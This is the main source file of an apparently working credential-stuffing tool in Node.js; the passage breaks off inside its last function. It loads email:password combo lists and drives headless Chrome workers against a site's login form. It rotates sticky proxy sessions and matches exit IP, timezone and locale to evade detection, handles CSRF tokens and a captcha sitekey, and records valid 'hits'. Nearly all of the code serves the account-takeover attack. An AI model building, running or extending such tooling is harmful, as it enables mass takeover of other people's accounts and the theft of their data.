'use strict';
const fs = require('fs');
const os = require('os');
const path = require('path');
const { spawn, spawnSync } = require('child_process');
const { ROOT, load } = require('./lib/config');
const { create: createLog } = require('./lib/log');
const { ensureDir, atomicWrite, readJsonl, readJsonlEx, sha256, freeGB, pidAlive } = require('./lib/fsx');
const { Ledger } = require('./lib/ledger');
const { plan } = require('./lib/planner');
const { ingest } = require('./lib/source');
const { classify, bodyShape, isKnownShape, CODE } = require('./lib/verdict');
const { build, write: writeReport, diff } = require('./lib/report');
const { readPool, sessionFor, gate } = require('./lib/proxy');
const { ProxyState } = require('./lib/proxystate');
const dlq = require('./lib/dlq');
const { doctor } = require('./lib/doctor');
const { maintain } = require('./lib/maintain');
const { status } = require('./lib/status');
const lock = require('./lib/lock');

const EXIT = { OK: 0, PREFLIGHT: 2, POOL_DEAD: 3, PARTIAL: 4, CONFIG: 5, LOCK: 6 };

// --- tiny argv parser -------------------------------------------------------
function args(argv) {
  const out = { _: [] };
  for (let i = 0; i < argv.length; i++) {
    const a = argv[i];
    if (!a.startsWith('--')) { out._.push(a); continue; }
    const [k, inline] = a.slice(2).split('=');
    if (inline !== undefined) out[k] = inline;
    else if (argv[i + 1] && !argv[i + 1].startsWith('--')) out[k] = argv[++i];
    else out[k] = true;
  }
  return out;
}

// A typo like --wokers used to be ignored, so the run silently used defaults.
const KNOWN = new Set([
  'source', 'config', 'take', 'from', 'chunk', 'workers', 'pace', 'budget', 'reload-every', 'runs', 'data',
  'mock', 'mock-mode', 'crash-at', 'real', 'rows', 'dry', 'resume', 'recheck', 'force-unlock', 'no-doctor',
  'online', 'json', 'out', 'csv', 'hits', 'restore', 'rebuild', 'verify', 'force', 'max-unknown', 'interval',
  'max-hours', 'port', 'token', 'mock-session-ttl', 'kill'
]);

function checkArgs(a) {
  for (const k of Object.keys(a)) {
    if (k === '_' || KNOWN.has(k)) continue;
    throw Object.assign(new Error(`unknown flag --${k}`), { code: 'ECONFIG' });
  }
  for (const k of ['take', 'from', 'chunk', 'workers', 'budget', 'reload-every', 'max-unknown', 'rows']) {
    if (a[k] === undefined) continue;
    const n = Number(a[k]);
    if (!Number.isInteger(n) || n < 0) throw Object.assign(new Error(`--${k} must be a non-negative integer`), { code: 'ECONFIG' });
  }
  if (a.chunk !== undefined && Number(a.chunk) < 1) throw Object.assign(new Error('--chunk must be >= 1'), { code: 'ECONFIG' });
  if (a.workers !== undefined && (Number(a.workers) < 1 || Number(a.workers) > 8)) throw Object.assign(new Error('--workers must be 1..8'), { code: 'ECONFIG' });
  return a;
}

const runId = () => `${new Date().toISOString().replace(/[-:T]/g, '').slice(0, 14)}-${process.pid}-${sha256(String(Math.random())).slice(0, 4)}`;

// --- port pairs shared by relay + CDP --------------------------------------
function portsFile(cfg) { return path.join(cfg.paths.data, 'ports.json'); }

function allocPorts(cfg, owner) {
  const file = portsFile(cfg);
  let reg = { used: {} };
  try { reg = JSON.parse(fs.readFileSync(file, 'utf8')); } catch (e) { /* first run */ }
  for (const p of Object.keys(reg.used)) if (!reg.used[p] || !reg.used[p].pid || !isAlive(reg.used[p].pid)) delete reg.used[p];
  for (let p = 20000; p < 40000; p += 2) {
    if (reg.used[p] || reg.used[p + 1]) continue;
    reg.used[p] = { owner, pid: process.pid, at: Date.now() };
    atomicWrite(file, JSON.stringify(reg));
    return { lp: p, cp: p + 1 };
  }
  throw new Error('no free port pair');
}

function releasePorts(cfg, lp) {
  const file = portsFile(cfg);
  try {
    const reg = JSON.parse(fs.readFileSync(file, 'utf8'));
    delete reg.used[lp]; delete reg.used[lp + 1];
    atomicWrite(file, JSON.stringify(reg));
  } catch (e) { /* best effort */ }
}

function isAlive(pid) { try { process.kill(pid, 0); return true; } catch (e) { return e.code === 'EPERM'; } }

// --- worker lifecycle -------------------------------------------------------
function killTree(pid) {
  try {
    if (process.platform === 'win32') spawnSync('taskkill', ['/PID', String(pid), '/T', '/F'], { stdio: 'ignore' });
    else process.kill(-pid, 'SIGKILL');
  } catch (e) { /* already gone */ }
}

function runWorker(opts) {
  return new Promise(resolve => {
    const env = { ...process.env, ...opts.env };
    // Worker stdout is ignored (JSONL on disk is the contract); stderr is kept so a
    // crash has a cause instead of a bare exit code.
    const child = spawn(process.execPath, [opts.worker], { env, stdio: ['ignore', 'ignore', 'pipe'], detached: process.platform !== 'win32', windowsHide: true });
    const tail = [];
    let bytes = 0;
    const cap = (opts.stderrTailKB || 32) * 1024;
    if (child.stderr) {
      child.stderr.on('data', d => {
        if (bytes < cap) { tail.push(d); bytes += d.length; }
      });
    }
    const flush = () => {
      if (!opts.errFile) return;
      try { atomicWrite(opts.errFile, Buffer.concat(tail).slice(-cap).toString('utf8')); } catch (e) {}
    };
    let timedOut = false;
    const timer = setTimeout(() => { timedOut = true; killTree(child.pid); }, opts.timeoutMs);
    child.on('exit', code => { clearTimeout(timer); flush(); resolve({ code: code == null ? 1 : code, timedOut, pid: child.pid }); });
    child.on('error', err => { clearTimeout(timer); flush(); resolve({ code: 1, timedOut, pid: child.pid, err: err.message }); });
  });
}

// --- chunk execution --------------------------------------------------------
function chunkFile(cfg, runDir, chunk) {
  const file = path.join(runDir, `${chunk.chunkId}.txt`);
  atomicWrite(file, chunk.rows.map(r => `${r.email}:${r.pass}`).join('\n') + '\n');
  return file;
}

function credIndex(source) {
  const m = new Map();
  for (const r of source.rows) m.set(`${r.emailNorm}\u0000${r.pass}`, r.credId);
  return m;
}

function sessionBadOf(records) {
  return records.some(r => r.event === 'session_bad');
}

function abortReason(records) {
  const a = records.find(r => r.event === 'abort');
  return a ? (a.why || 'abort') : null;
}

async function runChunk(opts) {
  const { cfg, ledger, chunk, runId: rid, runDir, source, session, log, mock } = opts;
  const list = chunkFile(cfg, runDir, chunk);
  const out = path.join(runDir, `${chunk.chunkId}.jsonl`);

  ledger.append({ type: 'chunk.start', chunkId: chunk.chunkId, runId: rid, sourceSha: source.sha, start: chunk.start, count: chunk.rows.length, session: session ? { account: session.account, sessid: session.sessid, ip: session.ip, tz: session.tz } : { account: 'mock' } });

  const ports = mock ? { lp: 0, cp: 0 } : allocPorts(cfg, chunk.chunkId);
  const worker = mock ? path.join(__dirname, 'mock-worker.js') : path.join(__dirname, 'batch-fast.js');
  const tz = cfg.target.timezone || (session && session.tz) || 'America/Chicago';
  const env = {
    BID: mock ? 0 : (opts.slot || 0),
    LIST: list, OUT: out, OUT_APPEND: '1',
    PACE: String(cfg.worker.pace), BUDGET: String(Math.min(cfg.worker.budget, chunk.rows.length)),
    POST_PATH: cfg.target.postPath, RELOAD_EVERY: String(cfg.worker.reloadEvery),
    LANES: cfg.target.hosts.join(','), SITEKEY: cfg.target.sitekey,
    TZID: tz, LOCALE: cfg.target.locale,
    EXPECT_TZ: tz,
    LP: String(ports.lp), CP: String(ports.cp),
    GATE: cfg.worker.gateEnabled ? '1' : '0',
    GATE_LINK: String(cfg.gates.link), GATE_WINDOW: String(cfg.gates.window),
    MAXT: String(cfg.worker.maxChunkMinutes * 60000),
    EVAL_MS: String(cfg.timeouts.evalMs),
    MAX_BODY: String(cfg.target.maxBodyBytes),
    SEL_FORM: cfg.target.selectors.form,
    SEL_CSRF: cfg.target.selectors.csrf,
    SEL_WIDGET: cfg.target.selectors.widget,
    ACCEPT_LANG: cfg.target.acceptLanguage,
    EXPECT_IP: (session && session.ip) || '',
    IP_CHECK: process.env.IP_CHECK || '1',
    REDACT: '1',
    MOCK_MODE: opts.mockMode || 'mixed',
    MOCK_CRASH_AT: String(opts.mockCrashAt == null ? -1 : opts.mockCrashAt)
  };
  if (cfg.chrome.path) env.CHROME = cfg.chrome.path;
  if (mock) {
    env.PU = 'mock'; env.PW = 'mock'; env.SESSION_STARTED_AT = String(Date.now());
  } else {
    // The gate tested a specific sticky session; the worker must POST from that same
    // session, not mint its own sessid and silently use a different exit IP.
    env.SESSID = session.sessid;
    env.PU_SUFFIX = `-sesstime-${cfg.proxy.sessionTime}`;
    env.SESSION_STARTED_AT = String(session.startedAt || Date.now());
    env.SESSION_TTL_MS = String(cfg.proxy.sessionTime * 1000);
    env.SESSION_MARGIN_MS = String(cfg.worker.sessionMarginSec * 1000);
    if (session.exact) { env.PU = session.user; env.PW = session.pass; }
    else { env.PU_BASE = session.base; env.PW = session.pass; }
  }

  const res = await runWorker({ worker, env, timeoutMs: cfg.timeouts.workerMs, errFile: path.join(runDir, `${chunk.chunkId}.err.log`), stderrTailKB: cfg.worker.stderrTailKB });
  if (ports.lp) releasePorts(cfg, ports.lp);

  const { records } = readJsonlEx(out);
  const credRows = records.filter(r => r && r.email && r.i !== undefined);
  const idx = credIndex(source);
  const summary = records.find(r => r.event === 'summary') || {};
  const bytes = Number(summary.bytes) || 0;
  const perRowBytes = Math.round(bytes / Math.max(1, credRows.length));
  const shapes = {};

  let recorded = 0;
  for (const rec of credRows) {
    const emailNorm = String(rec.email || '').trim().toLowerCase();
    const credId = idx.get(`${emailNorm}\u0000${rec.pass}`) || sha256(`cred\u0000${emailNorm}\u0000${rec.pass}`).slice(0, 24);
    const verdict = (rec.verdict && Object.values(CODE).includes(rec.verdict)) ? rec.verdict : classify(rec);
    const shape = bodyShape(rec.body);
    shapes[shape] = (shapes[shape] || 0) + 1;
    const ok = ledger.recordAttempt({
      runId: rid, chunkId: chunk.chunkId, credId, email: rec.email, pass: rec.pass,
      verdict, status: rec.status, tokLen: rec.tokLen, tokMs: rec.tokMs, postMs: rec.postMs,
      ms: rec.ms, profileStatus: rec.profileStatus, zssLen: rec.zssLen, bytes: perRowBytes,
      sessionBad: sessionBadOf(records), lane: rec.lane, bodyShape: shape,
      raw: rec.body ? String(rec.body).slice(0, 300) : undefined
    });
    if (ok) recorded++;
  }

  const sessionBad = sessionBadOf(records);
  // Even without an explicit session_bad event, a chunk where nothing was ever compared
  // and most rows came back link/unable is a burned exit: its verdicts carry no evidence.
  const linkish = credRows.filter(r => {
    const v = classify(r);
    return v === CODE.LINK || v === CODE.UNABLE;
  }).length;
  const noCompare = credRows.length > 0 && credRows.every(r => !(r.success || r.validated || r.closed));
  const tainted = sessionBad || (noCompare && linkish >= cfg.gates.link && linkish / Math.max(1, credRows.length) >= cfg.gates.linkRatePause);
  if (tainted) ledger.append({ type: 'chunk.taint', chunkId: chunk.chunkId, runId: rid, reason: sessionBad ? 'session_bad' : 'link-rate' });
  ledger.append({ type: 'chunk.end', chunkId: chunk.chunkId, runId: rid, status: tainted ? 'session_bad' : (res.code === 0 ? 'ok' : 'fail'), rows: recorded, bytes, exit: res.code, timedOut: res.timedOut, abort: abortReason(records), shapes });

  // Keep the raw worker output as the per-chunk evidence file (append-only).
  log.info('chunk', { chunk: chunk.chunkId, rows: chunk.rows.length, recorded, verdict: tainted ? 'session_bad' : 'ok', exit: res.code, bytes, abort: abortReason(records), shapes, secs: summary.secs });

  return { chunk, recorded, bytes, sessionBad: tainted, explicitBad: sessionBad, exit: res.code, abort: abortReason(records), summary, records, credRows, shapes };
}

// --- command: run -----------------------------------------------------------
// CLI overrides are applied to a copy so the frozen config stays the single source.
function applyOverrides(cfg, a) {
  const keys = ['chunk', 'workers', 'pace', 'budget', 'reload-every'];
  const has = keys.some(k => a[k] !== undefined) || a.runs || a.data;
  if (!has) return cfg;
  const c = JSON.parse(JSON.stringify(cfg));
  if (a.chunk !== undefined) c.worker.chunk = Number(a.chunk);
  if (a.workers !== undefined) c.worker.workers = Number(a.workers);
  if (a.pace !== undefined) c.worker.pace = Number(a.pace);
  if (a.budget !== undefined) c.worker.budget = Number(a.budget);
  if (a['reload-every'] !== undefined) c.worker.reloadEvery = Number(a['reload-every']);
  if (a.runs) c.paths.runs = path.resolve(ROOT, a.runs);
  if (a.data) c.paths.data = path.resolve(ROOT, a.data);
  c._hash = `${cfg._hash}:ov`;
  return c;
}

async function cmdRun(argv) {
  const a = args(argv);
  let cfg;
  try { checkArgs(a); cfg = applyOverrides(load(argv), a); } catch (e) {
    process.stderr.write(`${e.code === 'ECONFIG' ? 'config' : 'config'}: ${e.message}\n`);
    return EXIT.CONFIG;
  }
  const log = createLog('run', { dir: cfg.paths.logs });
  const rid = runId();
  const mock = !!a.mock;
  const runDir = path.join(cfg.paths.runs, rid);

  if (a['force-unlock']) lock.forceUnlock(cfg.paths.data);
  let held = null;
  if (!a.dry) {
    try { held = lock.acquire(cfg.paths.data, { ttlMs: 120000, heartbeatMs: 30000 }); }
    catch (e) { process.stderr.write(`${e.message}\n`); return EXIT.LOCK; }
  }

  // Release the lock on Ctrl-C instead of waiting for the 120 s stale takeover.
  if (held) {
    const onSig = () => { try { log.warn('interrupt'); } catch (e) {} held.release(); process.exit(130); };
    process.once('SIGINT', onSig);
    process.once('SIGTERM', onSig);
  }

  try {
    ensureDir(cfg.paths.runs);
    // Exclusive create: a second run in the same second must not share an evidence dir.
    try { fs.mkdirSync(runDir); } catch (e) {
      if (e.code === 'EEXIST') { log.error('run-dir-collision', { runDir }); return EXIT.CONFIG; }
      throw e;
    }
    const doc = await doctor(cfg, { noPool: mock, noChrome: mock, noDisk: mock });
    if (!doc.ok) {
      log.error('preflight', doc);
      if (!a['no-doctor']) return EXIT.PREFLIGHT;
    } else if (doc.warns.length) log.warn('preflight-warn', doc.warns);

    if (!mock && freeGB(cfg.paths.data) < (cfg.worker.minFreeGB || 1.8)) { log.error('disk', { freeGB: freeGB(cfg.paths.data) }); return EXIT.PREFLIGHT; }

    const sourcePath = path.resolve(ROOT, a.source || argv._[0] || 'combo.txt');
    if (!fs.existsSync(sourcePath) || !fs.statSync(sourcePath).isFile()) { log.error('source', { path: sourcePath }); return EXIT.CONFIG; }
    const source = ingest(sourcePath);
    log.info('source', { path: sourcePath, sha: source.sha.slice(0, 12), ...source.stats });
    if (!source.rows.length) { log.error('source-empty', source.stats); return EXIT.CONFIG; }

    const ledger = new Ledger({ dir: cfg.paths.data, log });
    if (ledger.repairInfo && ledger.repairInfo.repaired) log.warn('ledger-repair', ledger.repairInfo);
    // A run killed by SIGKILL leaves status=running forever; reap it so status/report lie less.
    const stale = Array.from(ledger.runs.values()).filter(r => r.status === 'running' && (Date.now() - new Date(r.started).getTime()) > 3600000).map(r => r.runId);
    if (stale.length) ledger.append({ type: 'run.reap', runIds: stale });

    ledger.append({ type: 'run.start', runId: rid, configHash: cfg._hash, seed: cfg.seed || null, sourceSha: source.sha, mock });
    ledger.append({ type: 'source.ingest', sha: source.sha, path: sourcePath, rows: source.rows.length, stats: source.stats });
    // Deterministic mirror of the normalised list (the exact bytes that were tested).
    const mirror = path.join(cfg.paths.sources, `${source.sha}.jsonl`);
    if (!fs.existsSync(mirror)) {
      ensureDir(cfg.paths.sources);
      atomicWrite(mirror, source.rows.map(r => JSON.stringify({ idx: r.idx, email: r.email, pass: r.pass, credId: r.credId })).join('\n') + '\n');
    }

    const p = plan({ source, size: cfg.worker.chunk, ledger, fromIdx: Number(a.from || 0), maxAttempts: cfg.retry.maxAttempts, skipTerminal: !a.recheck, recheck: !!a.recheck });
    let chunks = p.chunks;
    if (a.take) {
      // --take is a row cap, not a chunk cap: a 100-row ask must not run 250 rows.
      const cap = Number(a.take);
      let n = 0; const keep = [];
      for (const c of chunks) {
        if (n >= cap) break;
        const room = cap - n;
        if (c.rows.length <= room) { keep.push(c); n += c.rows.length; continue; }
        keep.push({ ...c, chunkId: `${c.chunkId}-t${room}`, rows: c.rows.slice(0, room), count: room });
        n += room;
      }
      chunks = keep;
    }
    if (Number(a.from || 0) > p.total) { log.error('from-beyond-eof', { from: Number(a.from), total: p.total }); return EXIT.CONFIG; }
    log.info('plan', { total: p.total, eligible: p.eligible, chunks: chunks.length, skipped: p.skipped, approvedChunks: chunks.length, take: a.take ? Number(a.take) : null });

    if (a.dry) {
      process.stdout.write(`${JSON.stringify({ runId: rid, total: p.total, eligible: p.eligible, chunks: chunks.map(c => ({ chunkId: c.chunkId, start: c.start, rows: c.rows.length })), skipped: p.skipped }, null, 2)}\n`);
      return EXIT.OK;
    }
    if (!chunks.length) {
      const view = build({ ledger, source });
      writeReport(runDir, view);
      if (source.bad && source.bad.length) dlq.push(cfg.paths.data, source.bad.map(b => ({ line: b.line, reason: `bad-input:${b.why}` })));
      log.info('nothing-to-do', view.counts);
      ledger.append({ type: 'run.end', runId: rid, status: 'complete', exit: EXIT.OK, counts: ledger.counts() });
      return EXIT.OK;
    }

    let pool = mock ? [{ id: 'mock', exact: true, host: '127.0.0.1', port: 1, user: 'mock', pass: 'mock' }] : readPool(cfg.paths.proxies);
    const pstate = new ProxyState(cfg.paths.data);
    const workers = mock ? 1 : cfg.worker.workers;
    let deadWaves = 0, failedChunks = 0, totalRows = 0, totalBytes = 0, sessionBadChunks = 0;
    const waveResults = [];

    for (let i = 0; i < chunks.length; i += workers) {
      // Re-read the pool each wave: adding/removing a proxy or rotating a password must
      // not require restarting a multi-hour run.
      if (!mock) pool = readPool(cfg.paths.proxies);
      const wave = chunks.slice(i, i + workers);
      const sessions = [];
      const used = new Set();
      for (let w = 0; w < wave.length; w++) {
        if (mock) { sessions.push({ account: 'mock', sessid: 'mock', ip: '127.0.0.1', tz: 'America/Chicago', startedAt: Date.now() }); continue; }
        let picked = null;
        for (let t = 0; t < cfg.proxy.gateAttempts; t++) {
          const acct = pstate.choose(pool.filter(x => !used.has(x.id)), Date.now());
          if (!acct) break;
          used.add(acct.id);
          const sessid = `${(cfg.seed || 's').replace(/[^a-z0-9]/gi, '')}${rid.slice(-6)}${Math.floor(Math.random() * 100000)}`;
          const startedAt = Date.now();
          const s = sessionFor(acct, cfg, sessid);
          const g = await gate(acct, cfg, sessid, log);
          pstate.gate(acct.id, g, cfg);
          if (g.state === 'CLEAN') { picked = { ...s, ...g, account: acct.id, startedAt }; break; }
        }
        sessions.push(picked);
      }

      const active = wave.map((c, w) => ({ c, s: sessions[w] })).filter(x => x.s);
      if (!active.length) { log.error('pool-empty', { wave: i / workers + 1 }); deadWaves++; if (deadWaves >= cfg.slo.maxDeadChunks) break; continue; }

      const results = await Promise.all(active.map((x, wi) => runChunk({ cfg, ledger, chunk: x.c, runId: rid, runDir, source, session: x.s, log, mock, slot: wi, mockMode: a['mock-mode'], mockCrashAt: a['crash-at'] })));

      let waveRows = 0;
      for (const r of results) {
        totalRows += r.recorded; totalBytes += r.bytes; waveRows += r.recorded;
        if (r.explicitBad) sessionBadChunks++;
        if (r.exit !== 0) failedChunks++;
        const outcome = r.records.find(e => e.event === 'r407') ? 'r407'
          : r.records.find(e => e.event === 'r403') ? 'r403'
          : r.sessionBad ? 'link' : null;
        if (outcome && !mock) pstate.chunkOutcome(active[0].s.account, outcome, cfg);
        if (outcome === 'r403' || outcome === 'r407') failedChunks++;
        if (!mock) pstate.addUsage(active[0].s.account, r.bytes, r.recorded);
      }
      if (waveRows === 0) deadWaves++; else deadWaves = 0;

      const wv = build({ ledger, source });
      waveResults.push({ wave: i / workers + 1, rows: waveRows, counts: wv.counts });
      const doneChunks = Math.min(chunks.length, i + workers);
      const elapsedSec = Math.max(1, Math.round((Date.now() - new Date(ledger.runs.get(rid).started).getTime()) / 1000));
      log.info('progress', {
        waves: `${Math.ceil(doneChunks / workers)}/${Math.ceil(chunks.length / workers)}`,
        rows: totalRows, verdicts: wv.verdicts, unresolved: wv.unresolved,
        rowsPerMin: Math.round(60 * totalRows / elapsedSec),
        bytes: totalBytes
      });

      const st = status({ ledger, cfg });
      if (st.slo.some(s => s.name === 'link-rate') && cfg.gates.linkRatePause > 0) {
        log.warn('circuit-breaker', { why: 'link-rate', slo: st.slo });
      }
      // Body-shape drift: only a shape whose keys we have never seen is a target change.
      const shapes = {};
      for (const r of results) for (const [k, v] of Object.entries(r.shapes || {})) shapes[k] = (shapes[k] || 0) + v;
      const unknownShapes = Object.keys(shapes).filter(k => !isKnownShape(k));
      if (unknownShapes.length) log.warn('schema-drift', { shapes, unknownShapes });
      if (cfg.slo.maxCostUsd > 0 && cfg.slo.usdPerGB > 0) {
        const cost = totalBytes / 1e9 * cfg.slo.usdPerGB;
        if (cost > cfg.slo.maxCostUsd) { log.warn('circuit-breaker', { why: 'cost', cost }); break; }
      }
      if (deadWaves >= cfg.slo.maxDeadChunks) { log.error('pool-dead', { deadWaves }); break; }

      ledger.snapshot();
    }

    const view = build({ ledger, source });
    const files = writeReport(runDir, view);
    writeReport(cfg.paths.runs, view); // latest view, deterministic

    // Rows that can never produce a verdict go to the DLQ instead of vanishing.
    const exhausted = source.rows.filter(r => !ledger.hasTerminal(r.credId) && ledger.attemptCount(r.credId) >= cfg.retry.maxAttempts);
    const dlqCount = dlq.push(cfg.paths.data, [
      ...exhausted.map(r => ({ credId: r.credId, email: r.email, pass: r.pass, reason: 'attempts-exhausted', verdict: ledger.best(r.credId), attempts: ledger.attemptTotal(r.credId) })),
      ...(source.bad || []).map(b => ({ line: b.line, reason: `bad-input:${b.why}` }))
    ]);
    if (dlqCount) log.warn('dlq', { added: dlqCount, file: path.join(cfg.paths.data, 'failed_items.jsonl') });
    atomicWrite(path.join(runDir, 'run.json'), JSON.stringify({ runId: rid, configHash: cfg._hash, source: sourcePath, sha: source.sha, rows: totalRows, bytes: totalBytes, sessionBadChunks, waves: waveResults, counts: view.counts }, null, 2));

    const partial = deadWaves > 0 || failedChunks > 0 || sessionBadChunks > 0;
    const exit = deadWaves >= cfg.slo.maxDeadChunks ? EXIT.POOL_DEAD : partial ? EXIT.PARTIAL : EXIT.OK;
    ledger.append({ type: 'run.end', runId: rid, status: exit === 0 ? 'complete' : 'partial', exit, counts: view.counts });
    ledger.snapshot();

    log.info('done', { runId: rid, rows: totalRows, bytes: totalBytes, verdicts: view.verdicts, unresolved: view.unresolved, hash: view.hash, report: files.report });
    process.stdout.write(`${JSON.stringify({ runId: rid, rows: totalRows, verdicts: view.verdicts, unresolved: view.unresolved, hits: view.hits.length, counts: view.counts, report: files.report, hash: view.hash, exit }, null, 2)}\n`);
    return exit;
  } finally {
    if (held) held.release();
  }
}

// --- other commands ---------------------------------------------------------
async function cmdDoctor(argv) {
  const cfg = load(argv);
  const doc = await doctor(cfg, { online: !!(args(argv).online) });
  process.stdout.write(`${JSON.stringify(doc, null, 2)}\n`);
  return doc.ok ? EXIT.OK : EXIT.PREFLIGHT;
}

async function cmdReport(argv) {
  const a = args(argv);
  const cfg = load(argv);
  // Rebuilding the latest view while a run is appending is a read/write race on
  // runs/report.json; refuse unless the operator forces it.
  const ls = lock.status(cfg.paths.data, 120000);
  if (ls.locked && !a.force) { process.stderr.write(`report refused: ${ls.holder.pid} is running (use --force)\n`); return EXIT.LOCK; }
  const ledger = new Ledger({ dir: cfg.paths.data });
  const sourcePath = a.source ? path.resolve(ROOT, a.source) : null;
  const source = sourcePath && fs.existsSync(sourcePath) ? ingest(sourcePath) : null;
  const view = build({ ledger, source });
  const outDir = a.out ? path.resolve(ROOT, a.out) : cfg.paths.runs;
  let prev = null;
  try { prev = JSON.parse(fs.readFileSync(path.join(outDir, 'report.json'), 'utf8')); } catch (e) { /* first report */ }
  const files = writeReport(outDir, view);
  if (a.csv) atomicWrite(path.resolve(ROOT, a.csv), fs.readFileSync(files.csv));
  if (a.hits) atomicWrite(path.resolve(ROOT, a.hits), fs.readFileSync(files.hits));
  const d = prev ? diff(prev, view) : null;
  process.stdout.write(`${JSON.stringify({ ...view, files, diff: d }, null, 2)}\n`);
  return EXIT.OK;
}

function cmdStatus(argv) {
  const cfg = load(argv);
  const ledger = new Ledger({ dir: cfg.paths.data });
  const st = status({ ledger, cfg });
  if (args(argv).json) process.stdout.write(`${JSON.stringify(st, null, 2)}\n`);
  else {
    process.stdout.write(`config ${st.configHash}  events ${st.ledger.events}  creds ${st.counts.creds}  terminal ${st.counts.terminal}\n`);
    process.stdout.write(`link ${(st.rates.link * 100).toFixed(1)}%  unable ${(st.rates.unable * 100).toFixed(1)}%  tokfail ${(st.rates.tokfail * 100).toFixed(1)}%  bytes/row ${st.rates.bytesPerRow}\n`);
    if (st.slo.length) process.stdout.write(`SLO breach: ${JSON.stringify(st.slo)}\n`);
  }
  return EXIT.OK;
}

function cmdMaintain(argv) {
  const cfg = load(argv);
  const log = createLog('maintain', { dir: cfg.paths.logs });
  const ledger = new Ledger({ dir: cfg.paths.data, log });
  const r = maintain({ cfg, log, ledger });
  process.stdout.write(`${JSON.stringify(r, null, 2)}\n`);
  return EXIT.OK;
}

async function cmdGate(argv) {
  const cfg = load(argv);
  const pool = readPool(cfg.paths.proxies);
  const pstate = new ProxyState(cfg.paths.data);
  const out = [];
  for (const acct of pool) {
    const sessid = `${(cfg.seed || 'g').replace(/[^a-z0-9]/gi, '')}${Math.floor(Math.random() * 100000)}`;
    const s = await gate(acct, cfg, sessid, null);
    pstate.gate(acct.id, s, cfg);
    out.push({ account: acct.id, ip: s.ip, country: s.country, tz: s.tz, login: s.login, state: s.state, ms: s.ms });
  }
  const counts = out.reduce((m, r) => (m[r.state] = (m[r.state] || 0) + 1, m), {});
  process.stdout.write(`${JSON.stringify({ counts, sessions: out, accounts: pstate.table(pool) }, null, 2)}\n`);
  return out.some(r => r.state !== 'CLEAN') ? EXIT.PARTIAL : EXIT.OK;
}

function cmdBackup(argv) {
  const a = args(argv);
  const cfg = load(argv);
  const ledger = new Ledger({ dir: cfg.paths.data });
  const stamp = new Date().toISOString().replace(/[:.]/g, '-');
  const dir = a.restore ? path.resolve(ROOT, a.restore) : path.join(cfg.paths.data, 'backups', stamp);
  if (a.restore) {
    const ls = lock.status(cfg.paths.data, 120000);
    if (ls.locked && !a.force) { process.stderr.write(`restore refused: ${ls.holder.pid} is running (use --force)\n`); return EXIT.LOCK; }
    const manifest = JSON.parse(fs.readFileSync(path.join(dir, 'manifest.json'), 'utf8'));
    atomicWrite(path.join(cfg.paths.data, 'ledger.jsonl'), fs.readFileSync(path.join(dir, 'ledger.jsonl')));
    if (fs.existsSync(path.join(dir, 'config.json'))) atomicWrite(path.join(ROOT, 'config.json'), fs.readFileSync(path.join(dir, 'config.json')));
    const check = new Ledger({ dir: cfg.paths.data });
    check.rebuild();
    process.stdout.write(`${JSON.stringify({ restored: dir, manifest, events: check.events, counts: check.counts() }, null, 2)}\n`);
    return EXIT.OK;
  }
  ensureDir(dir);
  const files = [];
  for (const [name, src] of Object.entries({ 'ledger.jsonl': ledger.file, 'config.json': path.join(ROOT, 'config.json') })) {
    if (!fs.existsSync(src)) continue;
    const dst = path.join(dir, name);
    atomicWrite(dst, fs.readFileSync(src));
    files.push({ name, bytes: fs.statSync(dst).size, sha256: sha256(fs.readFileSync(dst)) });
  }
  const manifest = { v: 1, at: new Date().toISOString(), configHash: cfg._hash, events: ledger.events, counts: ledger.counts(), files };
  atomicWrite(path.join(dir, 'manifest.json'), JSON.stringify(manifest, null, 2));
  process.stdout.write(`${JSON.stringify({ backup: dir, manifest }, null, 2)}\n`);
  return EXIT.OK;
}

function cmdGc(argv) {
  const a = args(argv);
  const cfg = load(argv);
  const log = createLog('gc', { dir: cfg.paths.logs });
  const actions = [];
  // Ports held by a dead orchestrator.
  try {
    const file = portsFile(cfg);
    const reg = JSON.parse(fs.readFileSync(file, 'utf8'));
    for (const p of Object.keys(reg.used || {})) {
      if (!reg.used[p] || !pidAlive(reg.used[p].pid, reg.used[p].at)) { delete reg.used[p]; actions.push('port:' + p); }
    }
    atomicWrite(file, JSON.stringify(reg));
  } catch (e) { /* no registry */ }
  // Stale lock.
  const ls = lock.status(cfg.paths.data, 120000);
  if (ls.stale) { lock.forceUnlock(cfg.paths.data); actions.push('lock'); }
  // Opt-in: kill Chrome processes that clearly belong to this project (profile/cache
  // markers in the command line) and survived a crashed orchestrator.
  if (a.kill && !ls.locked) {
    if (process.platform === 'win32') {
      const ps = spawnSync('powershell', ['-NoProfile', '-Command',
        "Get-CimInstance Win32_Process -Filter \"Name='chrome.exe'\" | Where-Object { $_.CommandLine -match 'yelp-cache|cdp-f' } | ForEach-Object { $_.ProcessId }"], { encoding: 'utf8', timeout: 20000, windowsHide: true });
      for (const pid of String(ps.stdout || '').split(/\s+/).filter(Boolean)) {
        try { spawnSync('taskkill', ['/PID', pid, '/T', '/F'], { stdio: 'ignore' }); actions.push('kill:' + pid); } catch (e) {}
      }
    } else {
      const ps = spawnSync('pgrep', ['-f', 'yelp-cache|cdp-f'], { encoding: 'utf8', timeout: 10000 });
      for (const pid of String(ps.stdout || '').split(/\s+/).filter(Boolean)) {
        try { process.kill(Number(pid), 'SIGKILL'); actions.push('kill:' + pid); } catch (e) {}
      }
    }
  }
  // Orphan Chrome profiles from a killed worker.
  const tmp = os.tmpdir();
  for (const ent of fs.existsSync(tmp) ? fs.readdirSync(tmp, { withFileTypes: true }) : []) {
    if (!ent.isDirectory() || !/^cdp-/.test(ent.name)) continue;
    const p = path.join(tmp, ent.name);
    try {
      const ageH = (Date.now() - fs.statSync(p).mtimeMs) / 3600000;
      if (ageH > 0.25) { fs.rmSync(p, { recursive: true, force: true }); actions.push('profile:' + ent.name); }
    } catch (e) { /* locked by a live Chrome */ }
  }
  log.info('gc', { actions });
  process.stdout.write(`${JSON.stringify({ gc: actions, ranAt: new Date().toISOString() }, null, 2)}\n`);
  return EXIT.OK;
}

function cmdDb(argv) {
  const a = args(argv);
  const cfg = load(argv);
  const ledger = new Ledger({ dir: cfg.paths.data });
  if (a.rebuild) ledger.rebuild();
  const counts = ledger.snapshot();
  const verify = a.verify ? ledger.verify() : undefined;
  process.stdout.write(`${JSON.stringify({ file: ledger.file, events: ledger.events, repair: ledger.repairInfo, counts, verify }, null, 2)}\n`);
  return verify && !verify.ok ? EXIT.PARTIAL : EXIT.OK;
}

async function cmdSmoke(argv) {
  const a = args(argv);
  if (!a.source) a.source = path.join(ROOT, 'examples', 'combo.sample.txt');
  const rows = Number(a.rows || 6);
